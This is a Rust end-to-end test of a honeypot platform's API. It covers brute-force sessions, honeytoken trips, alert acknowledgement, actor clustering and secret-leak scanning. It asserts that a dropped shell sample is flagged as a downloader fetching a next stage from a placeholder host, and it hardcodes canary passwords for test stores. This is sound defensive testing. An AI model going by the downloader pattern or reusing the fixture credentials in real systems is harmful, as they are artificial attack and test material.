    cfg: WorkersConfig,
    /// How far back from the events store's clock the live feed looks.
    tail_window_secs: u64,
    shared: &'a Shared,
    sinks: StoreSinks,
    bus: BusHandles,
    /// What the bus stamps its messages with.
    bus_clock: Arc<dyn Env>,
    /// Extra text to scan for secrets (real run: the backends' own dumps).
    dump: Option<&'a (dyn Fn() -> String + Sync)>,
    /// More values that must appear nowhere (real run: the stores' own credentials).
    canaries: Vec<String>,
}

async fn run(r: Run<'_>, seed: u64) {
    let shared = r.shared;
    r.bus.provisioner.provision(&topology()).await.unwrap();

    // The API on the stores the workers write, minting with the farm's honeytoken keyring.
    let minter = test_minter(&TestEnv::new(TEST_START_UNIX_SECS, seed ^ 0x70c));
    let port: Arc<dyn TokenMinter> = Arc::new(KeyringMinter {
        minter: minter.clone(),
        env: Arc::new(TestEnv::new(TEST_START_UNIX_SECS, seed ^ 0x70d)),
        next: std::sync::atomic::AtomicU32::new(61),
    });
    let pins = Arc::new(MemoryPinNotifier::default());
    let notifier: Arc<dyn PinNotifier> = pins.clone();
    let h = Harness::build_on(shared.api.clone(), relaxed(), move |b| {
        b.with_port::<dyn TokenMinter>(port)
            .with_port::<dyn PinNotifier>(notifier)
    })
    .await;
    let seen = Seen::default();
    let vic = h.token("vic", &["viewer"]);
    let ann = h.token("ann", &["analyst"]);
    let mut canaries = r.canaries.clone();
    // An API key: shown once (this response is not kept), then only its hash is stored.
    let key = h
        .post(
            "/api/v1/admin/api-keys",
            &h.token("ada", &["admin"]),
            json!({"name": "api e2e", "roles": ["viewer"]}),
        )
        .await;
    assert_eq!(key.status, StatusCode::CREATED, "{}", key.text());
    let api_key = key.json["token"].as_str().unwrap().to_owned();
    canaries.push(api_key.clone());
    let who = h.get("/api/v1/auth/whoami", &api_key).await;
    assert_eq!(who.status, StatusCode::OK, "{}", who.text());
    seen.keep(&who);

    // Deception mints a honeytoken; the value is shown once, to be planted on a decoy.
    let created = h
        .post(
            "/api/v1/honeytokens",
            &h.token("dee", &["deception"]),
            json!({"name": "api e2e bait", "kind": "api_key", "descriptor": "test-api-key",
                   "placements": [{"location": "/srv/app/.env"}]}),
        )
        .await;
    assert_eq!(created.status, StatusCode::CREATED, "{}", created.text());
    let planted_as = created.json["placements"][0]["id"].clone();
    assert!(planted_as.is_string(), "{}", created.json);
    let token = ApiToken {
        minter,
        id: created.json["id"].as_str().unwrap().parse().unwrap(),
        value: created.json["value"].as_str().unwrap().to_owned(),
        placement: u32::try_from(created.json["minter_placement"].as_u64().unwrap_or(61)).unwrap(),
    };
    // The projection made the row the workers' trip rows reference.
    let row = shared
        .workers
        .state
        .get::<Honeytoken>(token.id)
        .await
        .unwrap()
        .expect("the honeytoken row");
    assert_eq!(row.record.state, TokenState::Planted);
    assert!(!row.record.fingerprint.contains(&token.value));
    let sc = scenario(seed, &token);
    // The farm's side: the dropped file's bytes in the artifacts bucket.
    let put = shared
        .workers
        .objects
        .put(Bytes::from(sc.sample.clone()))
        .await
        .unwrap();
    assert_eq!(put.sha256.to_hex(), sc.sample_sha);

    // ---- Phase 1.
    let store = StoreHandles {
        backends: shared.workers.clone(),
        sinks: r.sinks,
    };
    publish(&r.bus, &sc.first).await;
    let started = Instant::now();
    let p = start_workers(&r.cfg, &r.bus, &store, &sc).await;
    wait_stored(shared.workers.events.as_ref(), &sc.ids_first, "phase 1").await;
    wait_idle(&p).await;

    // ---- The live feed follows the events store: every session once, to a subscriber.
    let tail = LiveTail::new(
        h.app.state().clone(),
        shared.api.events().clone(),
        h.app.port::<dyn SessionStore>().unwrap(),
        TailLimits {
            window_seconds: r.tail_window_secs,
            ..TailLimits::default()
        },
    );
    let hub = h.app.port::<LiveHub>().unwrap();
    let watcher = hub.subscribe("user:vic", None).unwrap();
    let live = tail.poll_once().await.unwrap();
    // The farm's events and what the pipeline derived from them (rows of the events store).
    assert!(live.rows >= sc.ids_first.len(), "{live:?}");
    assert_eq!(live.sessions, sc.sessions.len(), "{live:?}");
    assert_eq!(live.delivered, sc.sessions.len(), "{live:?}");
    assert_eq!(live.skipped, 0, "{live:?}");
    // Nothing new, nothing published.
    assert_eq!(tail.poll_once().await.unwrap().rows, 0);
    // A pin on the brute-force session: its next activity notifies the analyst.
    let pin = h
        .post(
            "/api/v1/live/pins",
            &ann,
            json!({"target": "session", "target_id": sc.brute}),
        )
        .await;
    seen.keep(&pin);
    assert_eq!(pin.status, StatusCode::CREATED, "{}", pin.text());

    // ---- The analyst acknowledges the per-source attempts alert of the brute force.
    let attempts = wait_alert(&h, &seen, &vic, "low.credential-attempt", |a| {
        a["source_ip"] == SRC_BRUTE
    })
    .await;
    let attempts_id = attempts["id"].as_str().unwrap().to_owned();
    let before = h.get(&format!("/api/v1/alerts/{attempts_id}"), &vic).await;
    seen.keep(&before);
    let ack = h
        .call_with(
            Method::POST,
            &format!("/api/v1/alerts/{attempts_id}/ack"),
            Some(&ann),
            Some(json!({})),
            &[("if-match", &before.etag())],
        )
        .await;
    seen.keep(&ack);
    assert_eq!(ack.status, StatusCode::OK, "{}", ack.text());
    assert_eq!(ack.json["status"], "acknowledged");
    let ack_revision = ack.json["revision"].as_u64().unwrap();
    // A stale tag is refused, and changes nothing.
    let stale = h
        .call_with(
            Method::POST,
            &format!("/api/v1/alerts/{attempts_id}/assign"),
            Some(&ann),
            Some(json!({"assignee": "user:ann"})),
            &[("if-match", &before.etag())],
        )
        .await;
    seen.keep(&stale);
    assert!(
        matches!(
            stale.status,
            StatusCode::CONFLICT | StatusCode::PRECONDITION_FAILED
        ),
        "{}",
        stale.text()
    );

    // ---- Phase 2: the pipeline updates the acknowledged alert.
    publish(&r.bus, &sc.second).await;
    wait_stored(shared.workers.events.as_ref(), &sc.ids_all, "phase 2").await;
    wait_idle(&p).await;
    let live = tail.poll_once().await.unwrap();
    assert_eq!(
        (live.rows, live.sessions, live.delivered),
        (1, 1, 1),
        "{live:?}"
    );
    assert_eq!(live.notified, 1, "{live:?}");
    let sent = pins.sent.lock().clone();
    assert_eq!(sent.len(), 1);
    assert_eq!(sent[0].owner, "user:ann");
    drop(watcher);
    let after = wait_alert(&h, &seen, &vic, "low.credential-attempt", |a| {
        a["id"] == attempts_id.as_str() && a["revision"].as_u64() > Some(ack_revision)
    })
    .await;
    // The analyst's change survived the pipeline's write…
    assert_eq!(after["status"], "acknowledged", "{after}");
    assert_eq!(after["acknowledged_by"], "user:ann", "{after}");
    // …and the pipeline's update (one more firing) survived the analyst's change.
    let row = shared
        .workers
        .state
        .get::<state_model::Alert>(attempts_id.parse().unwrap())
        .await
        .unwrap()
        .unwrap();
    assert!(row.record.occurrences >= 7, "{:?}", row.record);
    assert_eq!(
        row.record.status,
        state_model::AlertStatus::Acknowledged,
        "the alerts row mirrors the analyst's status"
    );
    let acked_list = all_items(
        &h,
        &seen,
        &format!("/api/v1/alerts?q={}", enc("status:acknowledged")),
        &vic,
        10,
    )
    .await;
    assert_eq!(ids_of(&acked_list), vec![attempts_id.clone()]);

    // ---- Four hours of silence: every session closes, the file is analysed. Sessions close
    // by when their messages reached the bus, so the workers' clock must be past the bus's.
    let behind = r
        .bus_clock
        .now()
        .duration_since(sc.env.now())
        .unwrap_or_default();
    sc.env.advance(behind + Duration::from_secs(4 * 3600));
    let deadline = Instant::now() + Duration::from_secs(90);
    loop {
        p.tick().await.unwrap();
        p.checkpoint().await.unwrap();
        let mut closed = true;
        for sid in sc.sessions.keys() {
            let id: SessionId = sid.parse().unwrap();
            let row = shared.workers.state.get::<SessionRow>(id).await.unwrap();
            closed &= row.is_some_and(|r| r.record.closed);
        }
        let analysed = shared
            .workers
            .state
            .list_all::<ObjectRecord>(vec![], 1_000)
            .await
            .unwrap()
            .iter()
            .any(|o| o.record.sha256 == sc.sample_sha && o.record.flagged);
        if closed && analysed && p.status().in_flight == 0 {
            break;
        }
        assert!(
            Instant::now() < deadline,
            "{}: closed={closed} analysed={analysed} {:?}",
            r.label,
            p.status()
        );
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    p.drain(Duration::from_secs(30)).await.unwrap();
    let elapsed = started.elapsed();

    // ---- Sessions: the list (paged at the store) and each detail agree with the stream.
    let listed = all_items(&h, &seen, "/api/v1/sessions?sort=started_at", &vic, 2).await;
    let listed_ids = ids_of(&listed);
    let unique: BTreeSet<&String> = listed_ids.iter().collect();
    assert_eq!(
        unique.len(),
        listed_ids.len(),
        "a session listed twice: {listed_ids:?}"
    );
    for (sid, e) in &sc.sessions {
        let s = listed
            .iter()
            .find(|s| s["id"] == sid.as_str())
            .unwrap_or_else(|| panic!("{}: session {sid} not listed: {listed_ids:?}", r.label));
        assert_eq!(s["source_ip"], e.source, "{sid}: {s}");
        assert_eq!(s["decoy_id"], e.decoy.as_str(), "{sid}: {s}");
        assert_eq!(s["credential_count"], e.credentials, "{sid}: {s}");
        assert_eq!(s["started_at"], json!(e.first), "{sid}: {s}");
        assert_eq!(s["ended_at"], json!(e.last), "{sid}: {s}");
        let d = get_ok(&h, &seen, &format!("/api/v1/sessions/{sid}"), &vic).await;
        let summary = if d["summary"].is_object() {
            &d["summary"]
        } else {
            &d
        };
        assert_eq!(summary["source_ip"], e.source, "{sid}: {d}");
        assert_eq!(summary["credential_count"], e.credentials, "{sid}: {d}");
        assert_eq!(
            summary["severity"], s["severity"],
            "{sid}: list and detail agree"
        );
    }
    // Sorted ascending by start, as asked.
    let starts: Vec<String> = listed
        .iter()
        .map(|s| s["started_at"].as_str().unwrap_or_default().to_owned())
        .collect();
    let mut sorted = starts.clone();
    sorted.sort();
    assert_eq!(starts, sorted, "sort=started_at");
    // Filters pushed down: by source, by decoy, by severity (set by the pipeline's alerts).
    let by_source = all_items(
        &h,
        &seen,
        &format!(
            "/api/v1/sessions?q={}",
            enc(&format!("source.ip:{SRC_BRUTE}"))
        ),
        &vic,
        10,
    )
    .await;
    assert_eq!(ids_of(&by_source), vec![sc.brute.clone()]);
    let on_ssh = all_items(
        &h,
        &seen,
        &format!("/api/v1/sessions?q={}", enc(&format!("decoy:{}", sc.d_ssh))),
        &vic,
        10,
    )
    .await;
    let on_ssh: BTreeSet<String> = ids_of(&on_ssh).into_iter().collect();
    assert_eq!(on_ssh, BTreeSet::from([sc.brute.clone(), sc.reuse.clone()]));
    let brute = listed
        .iter()
        .find(|s| s["id"] == sc.brute.as_str())
        .unwrap();
    assert!(
        matches!(brute["severity"].as_str(), Some("high" | "critical")),
        "the honeytoken alert raises the session: {brute}"
    );
    let internal = listed
        .iter()
        .find(|s| s["id"] == sc.internal.as_str())
        .unwrap();
    assert_eq!(internal["severity"], "critical", "{internal}");
    let severe = all_items(
        &h,
        &seen,
        &format!("/api/v1/sessions?q={}", enc("severity:critical")),
        &vic,
        10,
    )
    .await;
    assert!(ids_of(&severe).contains(&sc.internal), "{severe:?}");

    // ---- Alerts: the API lists exactly the pipeline's rows, with consistent references.
    let alerts = all_items(&h, &seen, "/api/v1/alerts?sort=-raised_at", &vic, 3).await;
    let rows = shared
        .workers
        .state
        .list_all::<state_model::Alert>(vec![], 10_000)
        .await
        .unwrap();
    let row_ids: BTreeSet<String> = rows.iter().map(|r| r.record.id.to_string()).collect();
    let api_ids: BTreeSet<String> = ids_of(&alerts).into_iter().collect();
    assert_eq!(
        api_ids, row_ids,
        "{}: the API lists the pipeline's alerts",
        r.label
    );
    let session_ids: BTreeSet<&str> = listed_ids.iter().map(String::as_str).collect();
    for a in &alerts {
        for s in a["sessions"].as_array().into_iter().flatten() {
            assert!(
                session_ids.contains(s.as_str().unwrap_or_default()),
                "alert {} names a session the API does not list: {s}",
                a["id"]
            );
        }
        let got = get_ok(
            &h,
            &seen,
            &format!("/api/v1/alerts/{}", a["id"].as_str().unwrap()),
            &vic,
        )
        .await;
        assert_eq!(got["id"], a["id"]);
        assert_eq!(got["status"], a["status"]);
    }
    let one = |rule: &str, source: &str| -> Value {
        let found: Vec<&Value> = alerts
            .iter()
            .filter(|a| a["rule"] == rule && a["source_ip"] == source)
            .collect();
        assert_eq!(found.len(), 1, "{rule} from {source}: {alerts:#?}");
        found[0].clone()
    };
    let trip = one("high.honeytoken-trip", SRC_BRUTE);
    assert_eq!(trip["decoy_id"], sc.d_ssh.as_str(), "{trip}");
    assert_eq!(trip["severity"], "high");
    assert!(
        trip["sessions"]
            .as_array()
            .unwrap()
            .iter()
            .any(|s| s == sc.brute.as_str())
    );
    let brute_force = one("low.bruteforce", SRC_BRUTE);
    assert_eq!(brute_force["decoy_id"], sc.d_ssh.as_str());
    one("low.credential-attempt", SRC_REUSE);
    let int = one("crit.internal-decoy", SRC_INTERNAL);
    assert_eq!(int["decoy_id"], sc.d_int.as_str());
    assert_eq!(int["severity"], "critical");
    let creds = alerts
        .iter()
        .filter(|a| a["rule"] == "med.session-credentials")
        .filter(|a| {
            a["sessions"]
                .as_array()
                .is_some_and(|s| s.iter().any(|x| x == sc.brute.as_str()))
        })
        .count();
    assert_eq!(creds, 1, "the closed brute-force session raises one alert");
    // Four quiet hours later the engine closed the acknowledged alert: the pipeline may
    // close, and the analyst's acknowledgement is kept.
    let acked = get_ok(&h, &seen, &format!("/api/v1/alerts/{attempts_id}"), &vic).await;
    assert_eq!(acked["status"], "closed", "{acked}");
    assert_eq!(acked["acknowledged_by"], "user:ann", "{acked}");
    assert!(
        acked["closed_by"]
            .as_str()
            .is_some_and(|c| c != "user:ann" && !c.is_empty()),
        "{acked}"
    );
    let row = rows
        .iter()
        .find(|r| r.record.id.to_string() == attempts_id)
        .unwrap();
    assert!(row.record.occurrences >= 7, "{:?}", row.record);
    assert_eq!(row.record.status, state_model::AlertStatus::Resolved);
    // Filters on alerts pushed down.
    let on_int = all_items(
        &h,
        &seen,
        &format!("/api/v1/alerts?q={}", enc(&format!("decoy:{}", sc.d_int))),
        &vic,
        10,
    )
    .await;
    assert!(on_int.iter().all(|a| a["decoy_id"] == sc.d_int.as_str()));
    assert!(!on_int.is_empty());

    // ---- Actors and campaigns: the cluster stage's rows, with consistent references.
    let actor_rows = shared
        .workers
        .state
        .list_all::<state_model::Actor>(vec![], 10_000)
        .await
        .unwrap();
    let actors = all_items(&h, &seen, "/api/v1/actors?include_retired=true", &vic, 1).await;
    let actor_ids: BTreeSet<String> = ids_of(&actors).into_iter().collect();
    let actor_row_ids: BTreeSet<String> =
        actor_rows.iter().map(|a| a.record.id.to_string()).collect();
    assert_eq!(
        actor_ids, actor_row_ids,
        "{}: the API lists the actors rows",
        r.label
    );
    let known_sources: BTreeSet<&str> = sc.sessions.values().map(|e| e.source).collect();
    for a in &actors {
        let id = a["id"].as_str().unwrap();
        let d = get_ok(&h, &seen, &format!("/api/v1/actors/{id}"), &vic).await;
        assert_eq!(d["id"], a["id"]);
        for addr in d["addresses"].as_array().into_iter().flatten() {
            assert!(
                known_sources.contains(addr.as_str().unwrap_or_default()),
                "actor {id} lists an address no session came from: {addr}"
            );
        }
        for s in d["timeline"].as_array().into_iter().flatten() {
            if let Some(sid) = s["session"].as_str() {
                assert!(
                    session_ids.contains(sid),
                    "actor {id}: unknown session {sid}"
                );
            }
        }
    }
    // Sessions naming an actor name a listed one.
    for s in &listed {
        if let Some(a) = s["actor_id"].as_str() {
            assert!(actor_ids.contains(a), "session {} names actor {a}", s["id"]);
        }
    }
    // The cluster made the brute-force session a member of an actor: the session names it,
    // and the actor shows the session's source, decoy and session.
    let brute_actor = listed
        .iter()
        .find(|s| s["id"] == sc.brute.as_str())
        .and_then(|s| s["actor_id"].as_str())
        .unwrap_or_else(|| panic!("{}: the brute-force session names no actor", r.label))
        .to_owned();
    let a = get_ok(&h, &seen, &format!("/api/v1/actors/{brute_actor}"), &vic).await;
    assert!(
        a["addresses"]
            .as_array()
            .unwrap()
            .iter()
            .any(|x| x == SRC_BRUTE),
        "{a}"
    );
    assert!(
        a["decoys"]
            .as_array()
            .unwrap()
            .iter()
            .any(|x| x == sc.d_ssh.as_str()),
        "{a}"
    );
    assert!(a["sessions"].as_u64() >= Some(1), "{a}");
    assert!(
        a["timeline"]
            .as_array()
            .unwrap()
            .iter()
            .any(|t| t["session"] == sc.brute.as_str()),
        "{a}"
    );
    let by_actor = all_items(
        &h,
        &seen,
        &format!(
            "/api/v1/sessions?q={}",
            enc(&format!("actor:{brute_actor}"))
        ),
        &vic,
        10,
    )
    .await;
    assert!(ids_of(&by_actor).contains(&sc.brute), "{by_actor:?}");
    let campaign_rows = shared
        .workers
        .state
        .list_all::<state_model::Campaign>(vec![], 10_000)
        .await
        .unwrap();
    let campaigns = all_items(&h, &seen, "/api/v1/campaigns", &vic, 1).await;
    assert_eq!(campaigns.len(), campaign_rows.len(), "{campaigns:#?}");
    for c in &campaigns {
        let d = get_ok(
            &h,
            &seen,
            &format!("/api/v1/campaigns/{}", c["id"].as_str().unwrap()),
            &vic,
        )
        .await;
        for a in d["actors"].as_array().into_iter().flatten() {
            assert!(
                actor_ids.contains(a["actor"].as_str().unwrap_or_default()),
                "{d}"
            );
        }
    }
    // Names and notes are kept by the API; merges need the clustering engine: refused, not lost.
    if let Some(a) = actors.first() {
        let id = a["id"].as_str().unwrap();
        let r = h
            .call_with(
                Method::PATCH,
                &format!("/api/v1/actors/{id}"),
                Some(&h.token("ivy", &["intel"])),
                Some(json!({"name": "Spray crew", "reason": "naming"})),
                &[("if-match", a["etag"].as_str().unwrap_or_default())],
            )
            .await;
        seen.keep(&r);
        assert_eq!(r.status, StatusCode::OK, "{}", r.text());
        assert_eq!(r.json["actors"][0]["name"], "Spray crew", "{}", r.text());
        let tag = r.json["actors"][0]["etag"]
            .as_str()
            .unwrap_or_default()
            .to_owned();
        let r = h
            .call_with(
                Method::POST,
                &format!("/api/v1/actors/{id}/merge"),
                Some(&h.token("ivy", &["intel"])),
                Some(json!({"actors": [id], "reason": "same crew"})),
                &[("if-match", tag.as_str())],
            )
            .await;
        seen.keep(&r);
        assert_eq!(r.status, StatusCode::CONFLICT, "{}", r.text());
    }

    // ---- Credential attempts: one per credential event, keyed hashes only, consistent with
    // the sessions' counts.
    let attempts = all_items(&h, &seen, "/api/v1/credentials/attempts", &vic, 2).await;
    let want: u64 = sc.sessions.values().map(|e| e.credentials).sum();
    assert_eq!(attempts.len() as u64, want, "{}: {attempts:#?}", r.label);
    for (sid, e) in &sc.sessions {
        let of = all_items(
            &h,
            &seen,
            &format!(
                "/api/v1/credentials/attempts?q={}",
                enc(&format!("session:{sid}"))
            ),
            &vic,
            50,
        )
        .await;
        assert_eq!(of.len() as u64, e.credentials, "{sid}");
        for a in &of {
            assert_eq!(a["source_ip"], e.source, "{a}");
            assert_eq!(a["decoy_id"], e.decoy.as_str(), "{a}");
            assert_eq!(a["service"], "ssh", "{a}");
            assert!(
                a["secret_hash"].as_str().is_some_and(|x| x.len() >= 32),
                "{a}"
            );
            assert!(a.get("secret").is_none(), "{a}");
        }
    }
    let hash_of = |user: &str, ip: &str| -> BTreeSet<String> {
        attempts
            .iter()
            .filter(|a| a["username"] == user && a["source_ip"] == ip)
            .filter_map(|a| a["secret_hash"].as_str().map(str::to_owned))
            .collect()
    };
    // The reused password: equal keyed hashes from both sources, without the clear text.
    let shared_hashes: BTreeSet<String> = hash_of("admin", SRC_BRUTE)
        .intersection(&hash_of("admin", SRC_REUSE))
        .cloned()
        .collect();
    assert_eq!(shared_hashes.len(), 1, "{attempts:#?}");
    let one = &attempts[0];
    let got = get_ok(
        &h,
        &seen,
        &format!(
            "/api/v1/credentials/attempts/{}",
            one["id"].as_str().unwrap()
        ),
        &vic,
    )
    .await;
    assert_eq!(&got, one);
    let by_user = all_items(
        &h,
        &seen,
        &format!(
            "/api/v1/credentials/attempts?q={}&sort=at",
            enc("username:svc-backup")
        ),
        &vic,
        10,
    )
    .await;
    assert_eq!(by_user.len(), 1, "{by_user:#?}");
    assert_eq!(by_user[0]["session_id"], sc.brute.as_str());

    // ---- Hostile content: attacker strings are data, in filters, sorts and cursors.
    hostile_reads(&h, &seen, &vic, &sc, attempts.len()).await;
    let again = all_items(&h, &seen, "/api/v1/sessions", &vic, 50).await;
    assert_eq!(again.len(), listed.len(), "the stores are intact");

    // ---- Artifacts: the dropped file, analysed by the malware stage.
    let artifacts = all_items(&h, &seen, "/api/v1/artifacts", &vic, 1).await;
    let objects = shared
        .workers
        .state
        .list_all::<ObjectRecord>(vec![], 1_000)
        .await
        .unwrap();
    assert_eq!(artifacts.len(), objects.len(), "{artifacts:#?}");
    let art = artifacts
        .iter()
        .find(|a| a["sha256"] == sc.sample_sha.as_str())
        .unwrap_or_else(|| panic!("{}: the dropped file is not listed", r.label));
    assert_eq!(art["size"], sc.sample.len());
    assert_eq!(art["file_type"], "script:sh", "{art}");
    assert!(
        art["capabilities"]
            .as_array()
            .unwrap()
            .iter()
            .any(|c| c == "downloader"),
        "{art}"
    );
    assert_eq!(art["source_ips"], json!([SRC_FILE]), "{art}");
    assert_eq!(art["decoys"], json!([sc.d_web]), "{art}");
    assert_eq!(art["sample_held"], true);
    let detail = get_ok(
        &h,
        &seen,
        &format!("/api/v1/artifacts/{}", sc.sample_sha),
        &vic,
    )
    .await;
    assert_eq!(detail["sha256"], sc.sample_sha.as_str());
    let next_stage = &detail["analysis"]["next_stages"][0];
    assert_eq!(
        next_stage["url"],
        format!("http://{SAMPLE_HOST}/b.sh"),
        "{detail}"
    );
    assert!(
        detail["recent_sightings"]
            .as_array()
            .unwrap()
            .iter()
            .any(|s| s["session_id"] == sc.file_session.as_str()),
        "{detail}"
    );
    let by_cap = all_items(
        &h,
        &seen,
        &format!("/api/v1/artifacts?q={}", enc("capability:downloader")),
        &vic,
        10,
    )
    .await;
    assert_eq!(ids_of_key(&by_cap, "sha256"), vec![sc.sample_sha.clone()]);

    // ---- Honeytoken trips: one, on the token planted on the SSH decoy, in the brute force.
    let trips = all_items(&h, &seen, "/api/v1/honeytokens/trips", &vic, 1).await;
    assert_eq!(trips.len(), 1, "{trips:#?}");
    let trip = &trips[0];
    assert_eq!(trip["token_id"], sc.token_id.to_string());
    assert_eq!(trip["session_id"], sc.brute.as_str(), "{trip}");
    assert_eq!(trip["decoy_id"], sc.d_ssh.as_str(), "{trip}");
    assert_eq!(trip["source_ip"], SRC_BRUTE, "{trip}");
    assert_eq!(trip["trip_source"], "credential", "{trip}");
    // The trip writer read the token's placement, so the trip names it (and with it the
    // decoy and the file the value was planted in).
    assert_eq!(trip["placement_id"], planted_as, "{trip}");
    let token = get_ok(
        &h,
        &seen,
        &format!("/api/v1/honeytokens/{}", sc.token_id),
        &vic,
    )
    .await;
    let tok_text = token.to_string();
    assert!(
        tok_text.contains(trip["id"].as_str().unwrap()) || token["trip_count"] == 1,
        "{token}"
    );
    let on_token = all_items(
        &h,
        &seen,
        &format!(
            "/api/v1/honeytokens/trips?q={}",
            enc(&format!("token:{}", sc.token_id))
        ),
        &vic,
        10,
    )
    .await;
    assert_eq!(on_token.len(), 1);
    // The session and the alert agree with the trip.
    assert!(trip_alerts_agree(&alerts, &sc.brute, SRC_BRUTE));

    // ---- The overview: the same figures, aggregated at the store.
    let start = i64::try_from(TEST_START_UNIX_SECS).unwrap();
    let from = Timestamp::from_unix_seconds(start - 3600).unwrap();
    let to = Timestamp::from_unix_seconds(start + 6 * 3600).unwrap();
    let o = get_ok(
        &h,
        &seen,
        &format!(
            "/api/v1/overview?from={}&to={}",
            enc(&from.to_string()),
            enc(&to.to_string())
        ),
        &vic,
    )
    .await;
    let cur = |v: &Value| v["current"].as_u64().unwrap_or(0);
    let sources: BTreeSet<&str> = sc.sessions.values().map(|e| e.source).collect();
    assert_eq!(cur(&o["sessions"]), sc.sessions.len() as u64, "{o:#}");
    assert_eq!(cur(&o["sources"]), sources.len() as u64, "{o:#}");
    assert_eq!(cur(&o["internal_hits"]), 1, "{o:#}");
    assert_eq!(cur(&o["token_trips"]), 1, "{o:#}");
    let by_sev: u64 = o["alerts"].as_array().into_iter().flatten().map(cur).sum();
    // Alerts are counted by when they were raised. All carry the scenario's dates but the one
    // about a link: a link has no time of its own, so alerting dates it with how far its lane
    // has got, which behind a real server can be the machine's time, outside these hours.
    let raised_later = |a: &&Value| {
        a["rule"] == "high.cluster-link"
            && a["raised_at"]
                .as_str()
                .and_then(|t| Timestamp::parse(t).ok())
                .is_some_and(|t| t > to)
    };
    let later = alerts.iter().filter(raised_later).count();
    assert_eq!(by_sev, (alerts.len() - later) as u64, "{o:#}");
    let sev_sessions: u64 = o["by_severity"]
        .as_array()
        .into_iter()
        .flatten()
        .map(cur)
        .sum();
    let with_sev = listed.iter().filter(|s| s["severity"].is_string()).count();
    assert_eq!(sev_sessions, with_sev as u64, "{o:#}");
    let brute_actor = listed
        .iter()
        .find(|s| s["id"] == sc.brute.as_str())
        .map(|s| s["actor_id"].clone())
        .unwrap_or_default();
    assert!(
        o["top_actors"]
            .as_array()
            .into_iter()
            .flatten()
            .any(|a| a["id"] == brute_actor || a["actor_id"] == brute_actor),
        "{o:#}"
    );
    assert_eq!(o["truncated"], false, "{o:#}");

    // ---- No secret anywhere: responses, rows, events, documents, the audit chain, logs.
    let events = stored(shared.workers.events.as_ref()).await;
    let mut docs = Vec::new();
    for k in DocKind::ALL {
        for d in store.sinks.docs.list(*k, 100_000).await.unwrap() {
            docs.push(serde_json::to_string(&d).unwrap());
        }
    }
    // The audit chain as the store holds it (the harness probe only reads the doubles).
    let audit = shared.api.audit_log().records().await.unwrap();
    assert!(!audit.is_empty());
    let (rows_text, row_counts) = every_row(shared.workers.state.as_ref()).await;
    eprintln!("{}: rows per table {row_counts:?}", r.label);

    let mut parts: Vec<(&str, String)> = vec![
        ("API responses", seen.all()),
        ("rows", rows_text),
        ("events", serde_json::to_string(&events).unwrap()),
        ("documents", docs.join("\n")),
        ("audit", format!("{audit:?}")),
        (
            "logs",
            String::from_utf8_lossy(&logs().bytes()).into_owned(),
        ),
    ];
    if let Some(d) = r.dump {
        parts.push(("backend dumps", d()));
    }
    for (what, text) in &parts {
        for (i, s) in sc.secrets.iter().chain(&canaries).enumerate() {
            assert!(
                !text.contains(s.as_str()),
                "{}: secret #{i} found in {what}",
                r.label
            );
        }
    }
    eprintln!(
        "{}: {} events, {} sessions, {} alerts through the API in {:.1} s",
        r.label,
        events.len(),
        listed.len(),
        alerts.len(),
        elapsed.as_secs_f64()
    );
    let _ = (&sc.file_session, &sc.novel, &sc.d_web);
}

// ---------------------------------------------------------------------------------------------
// Log capture: one process-wide subscriber, installed by the first run
// ---------------------------------------------------------------------------------------------

#[derive(Clone, Default)]
struct LogBuf(Arc<parking_lot::Mutex<Vec<u8>>>);

impl LogBuf {
    fn bytes(&self) -> Vec<u8> {
        self.0.lock().clone()
    }
}

impl std::io::Write for LogBuf {
    fn write(&mut self, b: &[u8]) -> std::io::Result<usize> {
        let mut g = self.0.lock();
        if g.len() < 64 * 1024 * 1024 {
            g.extend_from_slice(b);
        }
        Ok(b.len())
    }
    fn flush(&mut self) -> std::io::Result<()> {
        Ok(())
    }
}

fn logs() -> LogBuf {
    static LOGS: std::sync::OnceLock<LogBuf> = std::sync::OnceLock::new();
    LOGS.get_or_init(|| {
        let buf = LogBuf::default();
        let w = buf.clone();
        let sub = tracing_subscriber::fmt()
            .with_max_level(tracing::Level::DEBUG)
            .with_writer(move || w.clone())
            .with_ansi(false)
            .finish();
        let _ = tracing::subscriber::set_global_default(sub);
        buf
    })
    .clone()
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn farm_to_api_on_the_doubles() {
    let _logs = logs();
    let store_env = scenario_clock();
    let api_env: Arc<dyn Env> = Arc::new(TestEnv::new(TEST_START_UNIX_SECS + 4 * 3600, 3));
    let shared = shared_doubles(store_env.clone(), api_env);
    let cfg = workers_config(StoreKind::Memory);
    let sinks = StoreSinks::build(&shared.workers, store_env, &cfg.store.sinks).unwrap();
    let (bus, bus_clock) = memory_bus();
    run(
        Run {
            label: "doubles",
            cfg,
            tail_window_secs: 30 * 86_400,
            shared: &shared,
            sinks,
            bus,
            bus_clock,
            dump: None,
            canaries: vec![],
        },
        91,
    )
    .await;
}

// ---------------------------------------------------------------------------------------------
// The real backends
// ---------------------------------------------------------------------------------------------

/// NATS by digest, never pulled: the dev stack's (`deploy/dev/compose.yaml`, 2.15.3-alpine),
/// else the 2.12-alpine image rsh-bus's and rsh-workers' tests use.
const NATS_IMAGES: [&str; 2] = [
    "nats@sha256:558394a23dd3c36f2d3a64b51865fd09908010e80a542cea5e75c2af543ed62a",
    "nats@sha256:b270f5e2428354c0335612694d7dd2fb588148e567a5757fdff325ef9c9332e6",
];

/// Credentials of the throwaway stores: canaries, scanned for like captured passwords.
const PG_PASSWORD: &str = "pg-canary-5f0c-rsh-api-e2e";
const CH_PASSWORD: &str = "ch-canary-9a7d-rsh-api-e2e";
const S3_ACCESS_KEY: &str = "rsh-api-e2e-access";
const S3_SECRET_KEY: &str = "s3-canary-1e4b-rsh-api-e2e";
const NATS_PASSWORD: &str = "nats-canary-7c2d-rsh-api-e2e";

/// JetStream in Docker with a password user, provisioned; `None` without a local image.
async fn jetstream() -> Option<(BusHandles, dk::Container)> {
    let image = NATS_IMAGES.into_iter().find(|i| dk::present(i))?;
    let c = dk::start_with(
        "nats",
        image,
        &[],
        &["--memory", "256m"],
        &[
            "nats-server",
            "-js",
            "-sd",
            "/tmp/js",
            "--user",
            "rsh",
            "--pass",
            NATS_PASSWORD,
        ],
        4222,
    )?;
    let mut cfg = NatsConfig::new(format!("nats://127.0.0.1:{}", c.port));
    cfg.auth = NatsAuth::UserPassword {
        user: "rsh".into(),
        password: BusSecret::Inline(NATS_PASSWORD.into()),
    };
    let deadline = Instant::now() + Duration::from_secs(60);
    loop {
        let telemetry = Telemetry::default();
        if let Ok(js) = JetStreamBus::connect(&cfg, telemetry.clone()).await {
